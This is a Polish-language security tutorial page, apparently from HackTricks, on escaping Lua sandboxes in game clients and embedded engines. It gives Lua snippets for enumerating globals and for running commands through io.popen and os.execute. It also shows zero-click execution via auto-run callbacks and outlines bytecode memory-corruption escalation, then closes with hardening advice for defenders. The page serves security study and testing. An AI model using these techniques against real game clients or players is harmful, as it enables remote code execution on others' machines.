# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Omijanie piaskownic Lua (wbudowane maszyny wirtualne, klienci gier)

{{#include ../../../banners/hacktricks-training.md}}

Ta strona gromadzi praktyczne techniki wykrywania i opuszczania „piaskownic” Lua osadzonych w aplikacjach (zwłaszcza klientach gier, wtyczkach lub silnikach skryptowych w aplikacjach). Wiele silników udostępnia ograniczone środowisko Lua, ale pozostawia dostęp do potężnych zmiennych globalnych, które umożliwiają wykonanie dowolnych poleceń, a nawet natywne uszkodzenie pamięci, gdy dostępne są moduły ładujące kod bajtowy.

Najważniejsze informacje:
- Traktuj maszynę wirtualną jak nieznane środowisko: wylicz elementy _G i sprawdź, jakie niebezpieczne funkcje są dostępne.
- Gdy stdout/print jest zablokowane, wykorzystaj dowolny kanał interfejsu użytkownika/IPC w maszynie wirtualnej jako miejsce wyjścia, aby obserwować wyniki.
- Jeśli dostępne jest io/os, często oznacza to bezpośrednie wykonywanie poleceń (io.popen, os.execute).
- Jeśli dostępne są load/loadstring/loadfile, wykonanie spreparowanego kodu bajtowego Lua może naruszyć bezpieczeństwo pamięci w niektórych wersjach (weryfikatory ≤5.1 można obejść; w wersji 5.2 zrezygnowano z weryfikatora), umożliwiając zaawansowane wykorzystanie luk.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Wylicz elementy środowiska piaskownicy

- Zrzut środowiska globalnego pozwoli sporządzić wykaz dostępnych tabel i funkcji:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- Jeśli print() nie jest dostępne, wykorzystaj kanały wewnątrz maszyny wirtualnej. Przykład z maszyny skryptowej gry MMO dotyczącej urządzania domów, w której wyjście na czacie działa dopiero po wywołaniu dźwięku; poniższy kod tworzy niezawodną funkcję wyjścia:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Dostosuj ten wzorzec do badanego celu: każde pole tekstowe, powiadomienie, logger lub wywołanie zwrotne interfejsu użytkownika akceptujące ciągi znaków może służyć jako stdout podczas rozpoznania.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>Bezpośrednie wykonywanie poleceń, jeśli dostępne jest io/os

Jeśli piaskownica nadal udostępnia standardowe biblioteki io lub os, prawdopodobnie masz natychmiastową możliwość wykonywania poleceń:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- Kod jest wykonywany w procesie klienta; wiele warstw antycheatowych i antydebugowych blokujących zewnętrzne debugery nie powstrzyma tworzenia procesów wewnątrz maszyny wirtualnej.
- Sprawdź też: package.loadlib (ładowanie dowolnych bibliotek DLL/.so), require z modułami natywnymi, ffi LuaJIT (jeśli jest dostępne) oraz bibliotekę debug (może podnieść uprawnienia wewnątrz maszyny wirtualnej).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Wyzwalacze zero-click przez funkcje zwrotne uruchamiane automatycznie

Jeśli aplikacja hosta przesyła skrypty do klientów, a maszyna wirtualna udostępnia automatycznie uruchamiane funkcje (np. OnInit/OnLoad/OnEnter), umieść tam swój kod, aby skompromitować klienta natychmiast po załadowaniu skryptu:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Każda równoważna funkcja zwrotna (OnLoad, OnEnter itp.) pozwala uogólnić tę technikę, gdy skrypty są przesyłane i automatycznie wykonywane na kliencie.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Niebezpieczne funkcje, których należy szukać podczas rozpoznania

Podczas wyliczania elementów _G szukaj w szczególności:
- io, os: io.popen, os.execute, operacje na plikach, dostęp do środowiska.
- load, loadstring, loadfile, dofile: wykonywanie kodu źródłowego lub bajtowego; umożliwiają ładowanie niezaufanego kodu bajtowego.
- package, package.loadlib, require: dynamiczne ładowanie bibliotek i powierzchnia modułów.
- debug: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo i hooki.
- Tylko LuaJIT: ffi.cdef, ffi.load do bezpośredniego wywoływania kodu natywnego.

Minimalne przykłady użycia (jeśli dostępne):

API loadera Lua zmieniało się między wersjami: w Lua 5.1 `load` odczytuje dane z funkcji czytającej, a `loadstring` — z ciągu znaków; Lua 5.2 `load` akceptuje ciąg znaków lub funkcję czytającą, a `loadstring` jest przestarzałym odpowiednikiem.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>Opcjonalna eskalacja: nadużywanie loaderów kodu bajtowego Lua

Gdy load/loadstring/loadfile są dostępne, ale io/os są ograniczone, wykonanie spreparowanego kodu bajtowego Lua może prowadzić do ujawnienia i uszkodzenia pamięci. Kluczowe informacje:
- Lua ≤ 5.1 zawierała weryfikator kodu bajtowego, dla którego znane są metody obejścia.<sup>[[4]](#references)</sup>
- Lua 5.2 całkowicie usunęła weryfikator (oficjalne stanowisko: aplikacje powinny po prostu odrzucać wstępnie skompilowane fragmenty kodu), zwiększając powierzchnię ataku, jeśli ładowanie kodu bajtowego nie jest zabronione.<sup>[[2]](#references)[[3]](#references)</sup>
- Typowy przebieg: wyciek wskaźników za pośrednictwem wyjścia wewnątrz maszyny wirtualnej, spreparowanie kodu bajtowego w celu wywołania pomylenia typów (np. w okolicy FORLOOP lub innych kodów operacji), a następnie uzyskanie dowolnego odczytu/zapisu lub wykonania kodu natywnego.<sup>[[2]](#references)[[4]](#references)</sup>

Ta ścieżka zależy od silnika i wersji oraz wymaga inżynierii wstecznej. Szczegółowe analizy, prymitywy eksploatacyjne i przykładowe gadżety w grach znajdziesz w materiałach źródłowych.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Uwagi dotyczące wykrywania i wzmacniania zabezpieczeń (dla obrońców)

- Po stronie serwera: odrzucaj lub przepisuj skrypty użytkowników; stosuj listę dozwolonych bezpiecznych API; usuwaj lub wiąż z pustymi wartościami io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi.
- Po stronie klienta: uruchamiaj Lua z minimalnym _ENV, zabroń ładowania kodu bajtowego, przywróć rygorystyczny weryfikator kodu bajtowego lub kontrole podpisów oraz blokuj tworzenie procesów z procesu klienta.
- Telemetria: alarmuj o utworzeniu procesu potomnego przez gameclient krótko po załadowaniu skryptu; koreluj to ze zdarzeniami interfejsu użytkownika/czatu/skryptów.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Ten dom jest nawiedzony: RCE w kliencie AION (maszyna wirtualna Lua) sprzed dekady](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Analiza kodu bajtowego: odkrywanie luk w zabezpieczeniach Lua w Factorio](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): dyskusja o usunięciu weryfikatora kodu bajtowego](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Eksploatacja kodu bajtowego Lua 5.1 (gist z metodami obejścia weryfikatora i uwagami)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Dokumentacja referencyjna Lua 5.1](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Dokumentacja referencyjna Lua 5.2](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
